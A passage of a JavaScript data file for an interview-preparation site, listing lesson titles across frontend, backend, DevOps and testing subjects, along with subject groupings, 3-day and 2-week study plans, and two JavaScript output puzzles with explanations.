"mo-prom":"Prometheus and PromQL: rate, Counter vs Gauge, Alerts",
"mo-logs":"Structured Logging and Distributed Tracing Explained",
"mo-slo":"SLI vs SLO vs SLA, Error Budgets and Burn Rate",
"mo-incident":"Incident Management and Blameless Postmortems",
"git":"Git Interview Revision Notes for Developers and DevOps",
"ansible":"Ansible Interview Revision Notes",
"azure":"Azure Interview Revision Notes for DevOps",
"devsecops":"DevSecOps Interview Revision Notes",
"devops-rounds":"DevOps Scenario Questions and Interview Rounds",
"gt-core":"How Git Works Inside: Objects, Branches, HEAD, Index",
"gt-undo":"Git Reset vs Revert, Reflog and How to Undo Anything",
"gt-flow":"Git Branching Strategies: Trunk-Based vs Gitflow",
"gt-cases":"Git Scenario Questions: What Would You Do?",
"an-core":"Ansible Basics: Playbooks, Modules, Handlers, Idempotent",
"an-vars":"Ansible Variable Precedence, Conditions and Templates",
"an-roles":"Ansible Roles, Vault and Dynamic Inventory Explained",
"an-scale":"Ansible Rolling Updates: serial, forks, delegate_to",
"az-core":"Azure Entra ID, RBAC, Managed Identity and Policy",
"az-net":"Azure Networking: NSG, Private Endpoint, Front Door",
"az-compute":"Azure App Service vs Container Apps vs AKS, Storage",
"az-devops":"Azure DevOps Pipelines and Bicep Interview Questions",
"az-trouble":"Azure Troubleshooting Interview Scenarios",
"ds-shift":"SAST vs DAST vs SCA and Shift Left Explained",
"ds-secrets":"Secrets Management: Vault, Dynamic Secrets, Rotation",
"ds-policy":"Policy as Code, Runtime Security and Zero Trust",
"ds-cloud":"Cloud Hardening and Compliance: CIS, SOC 2, ISO 27001",
"dv-cases":"DevOps Production Scenario Questions with Answers",
"dv-design":"DevOps System Design Interview: Platform and CI/CD",
"dv-code":"DevOps Scripting Round: Python and Bash Tasks",
"dv-talk":"DevOps Behavioural Questions with STAR Examples",
"lx-disk":"Linux Disks: mount, fstab, LVM, RAID and Boot Process",
"lx-ssh":"SSH Keys, Bastion, Tunnels and Hardening Explained",
"lx-cmds":"Linux Command Output Questions: top, free, ss, dig",
"dk-registry":"Docker Image Tags, Registries and Multi-Platform Builds",
"dk-review":"Dockerfile Review Exercise: Find the Mistakes",
"k8-kubectl":"kubectl Commands for Interviews and the CKA Exam",
"k8-argo":"Argo CD Interview Questions: Sync, Self-Heal, Prune",
"k8-ops":"Kubernetes CRDs, Operators and Service Mesh Explained",
"k8-upgrade":"Kubernetes Cluster Upgrade, drain and etcd Backup",
"ci-gitlab":"GitLab CI Interview Questions: Stages, needs, rules",
"ci-trouble":"CI/CD Troubleshooting: Slow Pipelines and Flaky Tests",
"aw-edge":"AWS Route 53, CloudFront and WAF Interview Questions",
"aw-serverless":"AWS Serverless: Lambda, SQS, Step Functions, API Gateway",
"aw-ops":"AWS CloudWatch vs CloudTrail vs Config, GuardDuty",
"aw-trouble":"AWS Scenario Questions: AccessDenied, NAT Cost, 502",
"tf-build":"Terraform AWS VPC Example: Subnets, NAT, Routes",
"tf-trouble":"Terraform Scenario Questions: State Lock, Drift, Cycle",
"mo-grafana":"Grafana Dashboards and Alertmanager Routing Explained",
"mo-load":"Load Testing with k6, Little's Law and Capacity",
"manual-testing":"Manual Testing Interview Revision Notes",
"api-testing":"API Testing Interview Revision Notes",
"selenium":"Selenium WebDriver Interview Revision Notes",
"playwright":"Playwright Interview Revision Notes",
"test-frameworks":"Test Automation Framework Interview Revision Notes",
"performance-testing":"Performance Testing Interview Revision Notes",
"sql-testing":"SQL for Testers: Interview Revision Notes",
"mobile-testing":"Mobile App Testing Interview Revision Notes",
"qa-rounds":"QA and SDET Scenario Questions and Interview Rounds",
"mt-basics":"Testing Basics: Smoke vs Sanity, Principles, Levels",
"mt-design":"Boundary Value Analysis and Equivalence Partitioning",
"mt-cases":"How to Write Test Cases, Test Plan vs Test Strategy",
"mt-bugs":"Severity vs Priority, Bug Reports and Bug Life Cycle",
"mt-agile":"Agile Testing: STLC, Definition of Done, Shift Left",
"mt-nonfunc":"Security, Accessibility and Compatibility Testing Basics",
"mt-practice":"How Would You Test a Login Page, a Lift or a Pen?",
"ap-basics":"API Testing Basics: Status Codes, Methods, What to Check",
"ap-postman":"Postman Interview Questions: Variables, Scripts, Newman",
"ap-auto":"REST Assured and pytest API Test Examples",
"ap-adv":"API Authentication Tests, Contract Testing and Mocks",
"ap-cases":"API Testing Scenario Questions with Answers",
"sl-core":"Selenium Architecture and Locators: CSS vs XPath",
"sl-waits":"Selenium Waits: Implicit vs Explicit vs Fluent",
"sl-actions":"Selenium Frames, Windows, Alerts, Uploads, Shadow DOM",
"sl-testng":"TestNG Interview Questions: DataProvider, Parallel",
"sl-grid":"Selenium Grid 4, Headless Mode and WebDriver BiDi",
"sl-trouble":"Selenium Scenario Questions: Flaky and Slow Tests",
"pw-core":"Playwright Basics: Context, Page and Auto-Waiting",
"pw-locators":"Playwright Locators: getByRole, filter, Strict Mode",
"pw-fixtures":"Playwright Fixtures, storageState Login and Config",
"pw-network":"Playwright API Testing, Mocking with route, Clock",
"pw-ci":"Playwright in CI: Trace Viewer, Sharding, Flaky Tests",
"pw-move":"Selenium to Playwright Migration and Scenarios",
"fw-design":"Page Object Model and Test Framework Design",
"fw-bdd":"Cucumber BDD Interview Questions: Gherkin and Hooks",
"fw-data":"Test Data Management and Test Environments",
"fw-java":"Java and Python Questions for Automation Testers",
"fw-strategy":"What to Automate: Test Pyramid, ROI and Metrics",
"pf-basics":"Load vs Stress Testing, Percentiles and Throughput",
"pf-jmeter":"JMeter Interview Questions: Ramp-Up, Correlation",
"pf-k6":"k6 Load Testing: Thresholds, Open Model and CI",
"pf-analyse":"How to Find a Performance Bottleneck",
"sq-select":"SQL Queries for Testers: Duplicates, Second Highest",
"sq-joins":"SQL Joins for Testers with Examples",
"sq-checks":"Database and ETL Testing Interview Questions",
"mb-basics":"Mobile App Testing: Interruptions, Devices, Updates",
"mb-appium":"Appium Interview Questions: Architecture, Locators",
"qr-cases":"QA Situational Interview Questions with Answers",
"qr-coding":"SDET Coding Interview Questions with Solutions",
"qr-strategy":"Test Strategy Interview: Food Delivery App Example",
"qr-talk":"QA Interview: Tell Me About Yourself, Best Bug",
angular:'Angular Revision Notes: Signals, RxJS, DI and Forms',
vue:'Vue 3 Revision Notes: Visual Lessons for Interviews',
'ng-basics':'Angular Components, Templates and Data Binding',
'ng-comm':'Angular input(), output(), model() and ng-content',
'ng-directives':'Angular Directives and Pipes: Pure vs Impure Explained',
'ng-lifecycle':'Angular Lifecycle Hooks: Constructor vs ngOnInit',
'ng-signals':'Angular Signals: computed, effect and linkedSignal',
'ng-cd':'Angular Change Detection: OnPush, Zone.js and Zoneless',
'ng-di':'Angular Dependency Injection Interview Questions',
'ng-rxjs':'RxJS: switchMap vs mergeMap vs concatMap vs exhaustMap',
'ng-http':'Angular HttpClient, Interceptors and httpResource',
'ng-routing':'Angular Router: Guards, Lazy Loading and Resolvers',
'ng-forms':'Angular Reactive Forms vs Signal Forms vs ngModel',
'ng-state':'Angular State Management: Signals, NgRx, SignalStore',
'ng-perf':'Angular Performance: @defer, SSR and Hydration',
'ng-testing':'Angular Testing with TestBed and Vitest',
'ng-upgrade':'Angular Upgrade Guide, NgModules, Angular vs React',
'ng-cli':'Angular CLI, Project Structure and ng build Explained',
'ng-templates':'ng-template vs ng-container vs ng-content Explained',
'ng-styling':'Angular View Encapsulation, :host and Animations',
'ng-interop':'Angular toSignal, toObservable and the resource API',
'ng-dynforms':'Angular FormArray and ControlValueAccessor Examples',
'ng-security':'Angular Security: XSS, DomSanitizer, CSRF and Tokens',
'ng-arch':'Angular Architecture: Structuring Large Applications',
'ng-cdk':'Angular CDK and Angular Aria: Accessible UI Explained',
'ng-output':'Angular and RxJS Output Questions with Answers',
'ng-machine':'Angular Machine Coding: Searchable Table with Signals',
'vu-forms':'Vue Form Validation with Zod, v-model and Accessibility',
'vu-directives':'Vue Custom Directives and Plugins: v-click-outside',
'vu-async':'Vue Async Components, Suspense and Error Handling',
'vu-transition':'Vue Transition and TransitionGroup Explained',
'vu-query':'TanStack Query in Vue: Caching and Optimistic Updates',
'vu-render':'Vue Render Functions, h(), JSX and Generic Components',
'vu-security':'Vue Security: v-html, XSS, Unsafe Links and Tokens',
'vu-arch':'Vue Architecture: Structuring Large Applications',
'vu-output':'Vue Output Questions: Reactivity, watch and nextTick',
'vu-machine':'Vue Machine Coding: Build an Autocomplete',
'vu-basics':'Vue Directives Explained: v-if vs v-show, v-for and key',
'vu-reactivity':'Vue ref vs reactive: How Vue 3 Reactivity Works',
'vu-computed':'Vue computed vs watch vs watchEffect Explained',
'vu-comm':'Vue Props, Emits, v-model and provide/inject',
'vu-slots':'Vue Slots, Scoped Slots, Teleport and KeepAlive',
'vu-lifecycle':'Vue Lifecycle Hooks and Template Refs Explained',
'vu-composables':'Vue Composables and Composition API vs Options API',
'vu-router':'Vue Router: Navigation Guards and Lazy Loading',
'vu-pinia':'Pinia vs Vuex: Vue State Management Explained',
'vu-perf':'Vue Performance, Virtual DOM and Vapor Mode',
'vu-nuxt':'Nuxt SSR and Hydration: useFetch vs $fetch',
'vu-testing':'Vue with TypeScript and Testing with Vitest',
'vu-options':'Vue 2 to Vue 3 Migration and the Options API',
sysdesign:'Frontend System Design Course: Lessons and Case Studies',

'html-head':'HTML Head, Meta Tags and Document Structure Explained',
'html-parse':'How the Browser Parses HTML into the DOM',
'html-scripts':'async vs defer: Script Loading Interview Questions',
'html-a11y':'Semantic HTML and the Accessibility Tree Explained',
'html-a11yp':'Web Accessibility Interview Questions: ARIA in Practice',
'html-attrs':'HTML Global Attributes Every Developer Should Know',
'html-img':'Responsive Images: srcset, sizes and picture Explained',
'html-media':'HTML Video, iframe, SVG and Canvas Explained',
'html-forms':'HTML Forms and Native Validation Interview Questions',
'html-native':'Native HTML Elements: dialog, details, popover',
'html-wc':'Web Components and Shadow DOM Interview Questions',
'html-seo':'HTML Links, SEO and rel Attributes Explained',

'css-cascade':'CSS Specificity and the Cascade, Visualized',
'css-selectors':'CSS Selectors and Pseudo-classes Interview Questions',
'css-values':'CSS Units, Inheritance and Computed Values Explained',
'css-box':'CSS Box Model and Block Formatting Context Explained',
'css-display':'CSS display, visibility and overflow Explained',
'css-stack':'CSS Position and z-index Stacking Context Explained',
'css-layout':'Flexbox vs Grid: CSS Layout Interview Questions',
'css-recipes':'CSS Layout Recipes: Centering, Sticky, Holy Grail',
'css-type':'Web Fonts and CSS Typography Explained',
'css-anim':'CSS Transitions and Animations Interview Questions',
'css-modern':'Modern CSS: Container Queries, :has() and Nesting',
'css-responsive':'Responsive Design and Dark Mode Theming in CSS',
'css-arch':'CSS Architecture: BEM, CSS Modules and Tailwind',

'js-types':'JavaScript Types and Type Coercion Interview Questions',
'js-scope':'JavaScript Closures, Scope and Hoisting, Visualized',
'js-funcs':'JavaScript Functions: call, apply, bind and Currying',
'js-this':'JavaScript this and Prototypes Interview Questions',
'js-objects':'JavaScript Objects, Arrays, Map and Set Explained',
'js-classes':'JavaScript Classes and OOP Interview Questions',
'js-values':'Shallow vs Deep Copy in JavaScript: Values and References',
'js-loop':'JavaScript Event Loop: Microtasks vs Macrotasks, Visualized',
'js-async':'Promises and async/await Interview Questions',
'js-asyncpat':'JavaScript Async Patterns: Retry, Race, Cancel',
'js-iter':'JavaScript Iterators and Generators Explained',
'js-errors':'JavaScript Error Handling Interview Questions',
'js-modules':'ES Modules vs CommonJS and Bundling Explained',
'js-memory':'JavaScript Memory Leaks and Garbage Collection',
'js-meta':'JavaScript Proxy, Reflect and Symbols Explained',
'js-patterns':'JavaScript Design Patterns for Interviews',
'js-impl':'Implement Debounce, Throttle, Promise.all: JS Polyfills',
'js-output':'JavaScript Output Based Interview Questions',

'br-nav':'What Happens When You Type a URL in the Browser',
'br-net':'HTTP/1.1 vs HTTP/2 vs HTTP/3 for Frontend Developers',
'br-render':'Browser Rendering Pipeline: Reflow, Repaint, Composite',
'br-perf':'Frontend Runtime Performance and the 16ms Frame Budget',
'br-events':'Event Bubbling, Capturing and Delegation, Visualized',
'br-dom':'DOM APIs: MutationObserver and IntersectionObserver',
'br-apis':'Browser APIs Frontend Interviews Ask About',
'br-vitals':'Core Web Vitals: LCP, INP and CLS Explained',
'br-bundle':'Code Splitting, Lazy Loading and Bundle Size',
'br-workers':'Web Workers and Off-Main-Thread JavaScript',
'br-devtools':'Debugging with Chrome DevTools: Interview Guide',

'sec-xss':'XSS Attacks and Prevention for Frontend Developers',
'sec-csrf':'CSRF Attacks and SameSite Cookies Explained',
'sec-cors':'CORS and the Same-Origin Policy, Visualized',
'sec-csp':'Content Security Policy and Security Headers',
'sec-more':'Clickjacking, Open Redirects and Other Web Attacks',
'sec-tls':'HTTPS, TLS Handshake and Secure Contexts Explained',
'sec-3p':'Third-Party Scripts, iframes and Sandboxing Security',
'sec-auth':'JWT vs Session Cookies: Frontend Auth Security',
'sec-privacy':'Frontend Data Privacy and PII Handling',
'sec-checklist':'Frontend Security Checklist for Interviews',

'st-overview':'Browser Storage Compared: Cookies, localStorage, IndexedDB',
'st-cookies':'HTTP Cookies: HttpOnly, Secure, SameSite Explained',
'st-web':'localStorage vs sessionStorage Interview Questions',
'st-idb':'IndexedDB, Cache API and Storage Quotas Explained',
'st-privacy':'Third-Party Cookies and Storage Partitioning',
'st-offline':'Offline-First Web Apps and Background Sync',
'st-where':'Where Should Frontend State Live? URL, Memory, Storage',
'st-live':'Try Browser Storage APIs Live: Interactive Demo',

'ca-layers':'Web Caching Layers: Browser, CDN, Server Explained',
'ca-http':'HTTP Caching Headers: Cache-Control, ETag Explained',
'ca-strategy':'Production Web Caching Strategy for Frontend Apps',
'ca-cdn':'How CDNs Work: Edge Caching for Frontend Developers',
'ca-hints':'Preload, Prefetch and Preconnect Resource Hints',
'ca-sw':'Service Worker Caching Strategies Explained',
'ca-app':'Application-Level Caching in Frontend Apps',
'ca-next':'Next.js App Router Caching Explained',
'ca-memo':'Cache Invalidation and LRU Cache in JavaScript',

're-jsx':'JSX and React Components Interview Questions',
're-phases':'React Render and Commit Phases Explained',
're-state':'React State Updates and Batching, Visualized',
're-keys':'React Reconciliation and Keys Interview Questions',
're-hooks':'How React Hooks Work Under the Hood',
're-effects':'React useEffect Interview Questions and Pitfalls',
're-refs':'React useRef, forwardRef and Portals Explained',
're-context':'React Context API Interview Questions',
're-morehooks':'React Hooks Reference: useReducer, useId, useLayoutEffect',
're-customhooks':'React Custom Hooks: Design and Interview Questions',
're-fiber':'React Fiber, Reconciler and Scheduler Explained',
're-rerender':'Why React Components Re-render, Visualized',
're-perf':'React Performance Optimization Interview Questions',
're-patterns':'React Component Patterns: HOC, Render Props, Compound',
're-statemgmt':'Redux vs Zustand vs Context: React State Management',
're-ts':'TypeScript with React: Props, Events and Generics',
're-concurrent':'Concurrent React, Suspense and useTransition',
're-errors':'React Error Boundaries Explained',
're-forms':'React Forms: Controlled vs Uncontrolled Components',
're-data':'React Data Fetching: useEffect vs TanStack Query',
're-react19':'React 19 Features and the React Compiler Explained',
're-rsc':'SSR, Hydration and React Server Components',
're-next':'Next.js App Router Essentials for React Developers',
're-testing':'Testing React Apps: Jest and React Testing Library',
're-a11y':'Accessibility in React Interview Questions',
're-security':'React Security: XSS and dangerouslySetInnerHTML',
're-class':'React Class Components and Lifecycle Methods',
're-query':'TanStack Query Interview Questions: Keys, staleTime',
're-redux':'Redux Toolkit Interview Questions and Data Flow',
're-router':'React Router Interview Questions: Loaders, Guards',
're-suspense':'React Suspense and Lazy Loading Explained',
're-new':'React 19.3 and 19.2: What Is New',
're-output':'React Output Questions: Predict What It Logs',
're-solved':'React Machine Coding Questions with Solutions',
're-machine':'React Machine Coding Round: Approach and Practice',

'nx-intro':'What Is Next.js and What It Adds to React',
'nx-routing':'Next.js App Router: Routing, Layouts and Navigation',
'nx-rendering':'Next.js SSR vs SSG vs ISR vs Streaming Explained',
'nx-rsc':'Next.js Server vs Client Components in Practice',
'nx-data':'Next.js Data Fetching Patterns Interview Questions',
'nx-cache':'Next.js Caching and Revalidation Explained',
'nx-actions':'Next.js Server Actions and Mutations Explained',
'nx-handlers':'Next.js Route Handlers, proxy.ts and Middleware',
'nx-auth':'Next.js Authentication and Authorization Guide',
'nx-perf':'Next.js Performance, Metadata and SEO Optimization',
'nx-deploy':'Next.js Deployment, Docker and Runtime Config',
'nx-cc':'Next.js Cache Components and use cache Explained',
'nx-navigation':'Next.js Navigation, Prefetching and RSC Payload',
'nx-errors':'Next.js Error Handling: error.tsx, notFound, redirect',
'nx-security':'Next.js Security: Server Actions, Data Leaks, CSP',
'nx-upgrade':'Next.js 13 vs 14 vs 15 vs 16: What Changed',
'nx-testing':'How to Test and Debug Next.js Apps',
'nx-build':'Next.js Project: Search, Filters and Pagination',
'nx-case':'Next.js Case Study: Rendering an E-commerce Site',
'nx-pages':'Next.js Pages Router: getServerSideProps and More',

'sd-intro':'Frontend System Design Interview: How to Approach It',
'sd-req':'Frontend System Design: Requirements and Scope',
'sd-arch':'Frontend System Design: Client Architecture',
'sd-api':'Frontend System Design: REST vs GraphQL API Design',
'sd-state':'Frontend System Design: Data Model and Normalization',
'sd-perf':'Frontend System Design: Performance at Scale',
'sd-feed':'Design a News Feed with Infinite Scroll (Frontend)',
'sd-auto':'Design Autocomplete / Typeahead: Frontend System Design',
'sd-chat':'Design a Chat App: Frontend System Design',
'sd-grid':'Design a Large Data Grid: Frontend System Design',
'sd-cross':'Frontend System Design: i18n, a11y, Logging, Security',
'sd-scale':'Micro-frontends, Monorepos and Design Systems',

typescript:'TypeScript Revision Notes: Visual Lessons for Interviews',
testing:'Frontend Testing Revision Notes: Unit, Component, E2E',
tooling:'Git, npm, Bundlers and CI/CD: Revision Notes',
scenarios:'Real-World Frontend Scenarios: Interview Prep Lessons',
'sc-method':'How to Answer Scenario-Based Interview Questions',
'sc-prod':'Production Issue Scenarios for Frontend Interviews',
'sc-slow':'Performance Scenarios: Slow Pages and Memory Leaks',
'sc-data':'API Scenarios: Double Payment, Token Refresh, Dates',
'sc-forms':'Block Paste in Password Field and Handle Script Input',
'sc-react':'Scenario-Based React Interview Questions and Answers',
'sc-next':'Scenario-Based Next.js Interview Questions',
'sc-ui':'CSS, Mobile and Accessibility Scenario Questions',
'sc-team':'Situational Interview Questions for Developers',
rounds:'Frontend Coding and Behavioural Rounds: Prep Lessons',
'ts-why':'What TypeScript Does: Type Erasure, Structural Typing',
'ts-basics':'TypeScript any vs unknown vs never Explained',
'ts-objects':'TypeScript interface vs type: Interview Questions',
'ts-narrowing':'TypeScript Narrowing and Discriminated Unions',
'ts-functions':'TypeScript Function Types, Overloads and Callbacks',
'ts-generics':'TypeScript Generics and Constraints Explained',
'ts-mapped':'TypeScript keyof, typeof and Mapped Types Explained',
'ts-conditional':'TypeScript Conditional Types and infer Explained',
'ts-utility':'TypeScript Utility Types: Pick, Omit, Partial and More',
'ts-boundaries':'TypeScript satisfies, Branded Types and zod Validation',
'ts-config':'tsconfig Explained: strict Mode, target, lib, .d.ts',
'ts-practice':'TypeScript Interview Practice Questions with Answers',
'te-strategy':'Testing Pyramid vs Testing Trophy for Frontend',
'te-unit':'Unit Testing with Vitest and Jest: Interview Guide',
'te-doubles':'Mock vs Stub vs Spy vs Fake, and Fake Timers',
'te-network':'Mocking API Calls with MSW in Frontend Tests',
'te-component':'Component Testing with React Testing Library',
'te-e2e':'Playwright End-to-End Testing Interview Questions',
'te-visual':'Visual Regression and Accessibility Testing with axe',
'te-practice':'Flaky Tests, TDD and Contract Testing Explained',
'to-git':'Git Merge vs Rebase, Visualized',
'to-gitteam':'git reset vs revert, bisect and Branching Strategies',
'to-npm':'npm install vs npm ci, Semver and Lockfiles',
'to-bundlers':'How Bundlers Work: Vite vs webpack Explained',
'to-transpile':'Transpiling vs Polyfills and Source Maps Explained',
'to-lint':'ESLint vs Prettier, Husky and lint-staged Explained',
'to-cicd':'CI/CD Pipeline for Frontend: Interview Questions',
'to-release':'Feature Flags, Canary Releases and Error Monitoring',
'ir-complexity':'Big-O for Frontend Interviews: JavaScript Examples',
'ir-patterns':'Sliding Window, Two Pointers, Stack in JavaScript',
'ir-trees':'Tree and Recursion Questions for Frontend Interviews',
'ir-otp':'Machine Coding: OTP Input and Star Rating in React',
'ir-explorer':'Machine Coding: File Explorer and Nested Comments',
'ir-vanilla':'Vanilla JavaScript Machine Coding Interview Questions',
'ir-behaviour':'Behavioural Interview Questions: STAR Method Examples',
'ir-lead':'Lead Frontend Engineer Interview Questions',
'br-realtime':'WebSocket vs SSE vs Polling: Interview Questions',
'br-i18n':'Frontend i18n: Intl, Plurals, RTL and Time Zones',
'ca-pwa':'Progressive Web Apps: Manifest, Install and Offline'
};
// Homepage content (plans, module groups, sample questions), the About and Privacy pages, and the footer.
// Used by the app (engine.js) and by the pre-rendered pages (gh_build.js).
// Subjects. Each one gets a row on the homepage, a link in the top bar and its own page at /<id>/ with its topics and plans.
// To add one: create its modules, then add an entry here. The id must not be the id of a module or a lesson ("testing" is a Frontend module).
const TRACKS=[
{id:'frontend',title:'Frontend',seo:'Frontend Interview Preparation: Topics and Study Plans',desc:'Frontend interview prep: {m} topics from HTML, CSS and JavaScript to React, Next.js and system design, {q} questions, and 3-day and 2-week plans.',lead:'From the first HTML tag to system design, in the order interviews tend to go deeper.',groups:[
['Core web','What every round starts with',['html','css','js','browser']],
['Security and data','Where senior candidates stand out',['security','storage','caching']],
['Frameworks and language','What you use every day',['typescript','react','nextjs','angular','vue']],
['Engineering and interviews','The rest of the loop',['testing','tooling','sysdesign','rounds','scenarios']]]},
{id:'backend',title:'Backend',seo:'Backend Interview Preparation: Node.js and Python',desc:'Backend interview prep: {n} lessons and {q} questions on Node.js, Express, NestJS, Python, Django, FastAPI and Flask, plus 3-day revision plans.',lead:'Node.js and Python, from how they run your code to the frameworks teams use.',groups:[
['Node.js','The runtime and its frameworks',['nodejs','express','nestjs']],
['Python','The language and its frameworks',['python','django','fastapi','flask']]]},
{id:'devops',title:'DevOps',seo:'DevOps Interview Preparation: Docker, Kubernetes, AWS',desc:'Prepare for a DevOps interview with {n} lessons and {q} questions on Linux, Docker, Kubernetes, CI/CD, AWS, Azure, Terraform, Ansible and more.',lead:'How code gets to production, and how it keeps running there.',groups:[
['Foundations','Asked in every DevOps round',['linux','git','docker']],
['Delivery','From a commit to a running system',['cicd','kubernetes']],
['Cloud and infrastructure','Servers, networks and how to create them',['aws','azure','terraform','ansible']],
['Running it safely','Keeping an eye on it, and keeping attackers out',['monitoring','devsecops']],
['The interview','Scenarios, design, scripting and your stories',['devops-rounds']]]},
{id:'software-testing',title:'Testing',seo:'Software Testing Interview Preparation: Manual and QA',desc:'Prepare for a QA or SDET interview with {n} lessons and {q} questions on manual testing, SQL, API testing, Selenium, Playwright, JMeter, Appium and more.',lead:'From the first test case to automation that a team can trust.',groups:[
['Foundations','Asked in every testing round',['manual-testing','sql-testing','api-testing']],
['Automation','Tools, and how to build with them',['selenium','playwright','test-frameworks']],
['Speed and phones','For larger products and special roles',['performance-testing','mobile-testing']],
['The interview','Situations, coding, strategy and your stories',['qa-rounds']]]}];
// Subjects that aren't written yet. Only the private preview sets this, so the live site never shows an empty subject.
const SOON=typeof PREVIEW_SOON==='undefined'?[]:PREVIEW_SOON;
const trackOf=id=>TRACKS.find(t=>t.groups.some(g=>g[2].includes(id)));
const trackMods=(M,m)=>{const ids=trackOf(m.id).groups.flatMap(g=>g[2]),i=ids.indexOf(m.id),at=k=>M.find(x=>x.id===ids[k]);return{prev:at(i-1),next:at(i+1)};};
// A plan without a track belongs to the first subject.
const PLANS=[
{id:'3d',tab:'3 days',link:'3-day plan',note:'Only the topics that come up most. Read the interview questions in each lesson, and skip what you already know.',days:[
 ['JavaScript',['js-scope','js-this','js-loop','js-async','js-values','js-impl','js-output']],
 ['React and the browser',['re-rerender','re-effects','re-hooks','re-keys','re-perf','br-nav','br-vitals']],
 ['Design, security and your stories',['sec-xss','ca-http','sd-intro','sd-auto','re-machine','ir-patterns','ir-behaviour']]]},
{id:'2w',tab:'2 weeks',link:'2-week plan',note:'One theme a day, with time to practice. Finish each day with the module’s quiz or flashcards.',days:[
 ['HTML and accessibility',['html-scripts','html-a11y','html-forms','html-img']],
 ['CSS',['css-cascade','css-box','css-stack','css-layout']],
 ['JavaScript core',['js-types','js-scope','js-this','js-values']],
 ['Async JavaScript',['js-loop','js-async','js-asyncpat']],
 ['Coding practice',['js-impl','js-output','ir-complexity','ir-patterns']],
 ['Browser and performance',['br-nav','br-render','br-events','br-vitals']],
 ['TypeScript',['ts-basics','ts-narrowing','ts-generics','ts-utility']],
 ['React core',['re-keys','re-hooks','re-effects','re-rerender']],
 ['React in depth',['re-perf','re-redux','re-suspense','re-new']],
 ['Next.js',['nx-rendering','nx-rsc','nx-cc','nx-actions']],
 ['Security, storage and caching',['sec-xss','sec-cors','st-where','ca-http']],
 ['Testing and tooling',['te-strategy','te-component','to-git','to-cicd']],
 ['System design',['sd-intro','sd-arch','sd-feed','sd-auto']],
 ['Machine coding and behavioural',['re-solved','ir-otp','ir-behaviour','ir-lead']]]},
{id:'node3',track:'backend',tab:'Node.js in 3 days',note:'The topics that come up most in Node.js rounds. Say your answers aloud before you open them.',days:[
 ['How Node works',['nd-arch','nd-loop','nd-async','nd-streams','nd-output']],
 ['APIs and data',['nd-express','ex-errors','nd-rest','nd-auth','nd-db','nd-cache']],
 ['Frameworks, production and coding',['ns-pipeline','nd-scale','nd-security','nd-prod','nd-machine']]]},
{id:'py3',track:'backend',tab:'Python in 3 days',note:'The topics that come up most in Python rounds. Run and change the examples as you go.',days:[
 ['The language',['py-basics','py-collections','py-functions','py-decorators','py-iter','py-output']],
 ['How it runs',['py-oop','py-memory','py-gil','py-async']],
 ['Backend and coding',['py-web','dj-orm','fa-depends','py-db','py-testing','py-prod','py-machine']]]},
{id:'qa3',track:'software-testing',tab:'Manual in 3 days',note:'For manual testing roles. Answer each situation aloud before you open it.',days:[
 ['The basics',['mt-basics','mt-design','mt-cases','mt-bugs']],
 ['SQL and APIs',['sq-select','sq-joins','ap-basics','ap-postman']],
 ['Teams and situations',['mt-agile','mt-nonfunc','mt-practice','qr-cases','qr-talk']]]},
{id:'sdet2w',track:'software-testing',tab:'Automation in 2 weeks',note:'For SDET and automation roles. Choose Selenium or Playwright first, and type the examples yourself.',days:[
 ['Testing basics',['mt-basics','mt-design','mt-bugs']],
 ['SQL',['sq-select','sq-joins','sq-checks']],
 ['APIs',['ap-basics','ap-postman']],
 ['API automation',['ap-auto','ap-adv','ap-cases']],
 ['Language',['fw-java','qr-coding']],
 ['Selenium',['sl-core','sl-waits','sl-actions']],
 ['Selenium in a suite',['sl-testng','sl-grid','sl-trouble']],
 ['Playwright',['pw-core','pw-locators','pw-fixtures']],
 ['Playwright in a suite',['pw-network','pw-ci','pw-move']],
 ['Framework design',['fw-design','fw-bdd','fw-data']],
 ['Performance',['pf-basics','pf-jmeter','pf-k6','pf-analyse']],
 ['Mobile and the rest',['mb-basics','mb-appium','mt-nonfunc']],
 ['Strategy',['fw-strategy','qr-strategy','mt-practice']],
 ['Situations and your stories',['qr-cases','qr-talk']]]},
{id:'do3',track:'devops',tab:'3 days',link:'3-day plan',note:'The questions that come up most. Say the diagnosis in the troubleshooting lessons aloud before you open it.',days:[
 ['Linux, Docker and pipelines',['lx-proc','lx-net','lx-trouble','dk-file','dk-trouble','ci-pipeline','ci-deploy']],
 ['Kubernetes',['k8-arch','k8-work','k8-net','k8-health','k8-scale','k8-trouble']],
 ['Cloud and operations',['aw-iam','aw-vpc','aw-design','tf-core','tf-state','mo-slo','dv-cases','dv-talk']]]},
{id:'do2w',track:'devops',tab:'2 weeks',link:'2-week plan',note:'One theme a day. Finish each day with the topic’s quiz or flashcards, and try the commands on your own machine.',days:[
 ['Linux',['lx-files','lx-proc','lx-disk','lx-bash']],
 ['Networking',['lx-ssh','lx-net','lx-web','lx-cmds','lx-trouble']],
 ['Git and Docker basics',['gt-core','gt-undo','dk-what','dk-file','dk-run']],
 ['Docker in practice',['dk-compose','dk-registry','dk-secure','dk-review','dk-trouble']],
 ['Pipelines',['ci-pipeline','ci-actions','ci-jenkins','ci-gitlab']],
 ['Releasing safely',['gt-flow','ci-deploy','ci-secure','ci-trouble']],
 ['Kubernetes core',['k8-arch','k8-kubectl','k8-work','k8-net','k8-config']],
 ['Kubernetes in production',['k8-health','k8-scale','k8-secure','k8-trouble']],
 ['Kubernetes delivery',['k8-helm','k8-argo','k8-ops','k8-upgrade']],
 ['Your cloud: AWS (or Azure)',['aw-iam','aw-vpc','aw-compute','aw-edge','aw-storage']],
 ['Cloud, continued',['aw-data','aw-serverless','aw-ops','aw-design','aw-trouble']],
 ['Infrastructure as code',['tf-core','tf-state','tf-lang','tf-build','tf-trouble','an-core']],
 ['Monitoring and reliability',['mo-basics','mo-prom','mo-slo','mo-incident','mo-load']],
 ['Security and your stories',['ds-shift','ds-secrets','dv-cases','dv-design','dv-talk']]]}];
const planTrack=p=>p.track||TRACKS[0].id;
const PUZZLES=[
{q:'What does this log?',code:"console.log('A');\nsetTimeout(() => console.log('B'));\nPromise.resolve()\n  .then(() => console.log('C'));\nconsole.log('D');",o:['A B C D','A D B C','A D C B','A C D B'],a:2,e:'Synchronous code runs first (A, D). Then the microtask queue is emptied, so the promise logs C. The timer is a separate task and waits until after that.',l:'js-loop',t:'the event loop'},
{q:'What does this log?',code:"for (var i = 0; i < 3; i++) {\n  setTimeout(() => console.log(i));\n}",o:['0 1 2','3 3 3','2 2 2','undefined, three times'],a:1,e:'var creates one variable for the whole loop. By the time the timers run, the loop has finished and i is 3. With let, each turn gets its own i.',l:'js-scope',t:'closures and scope'},
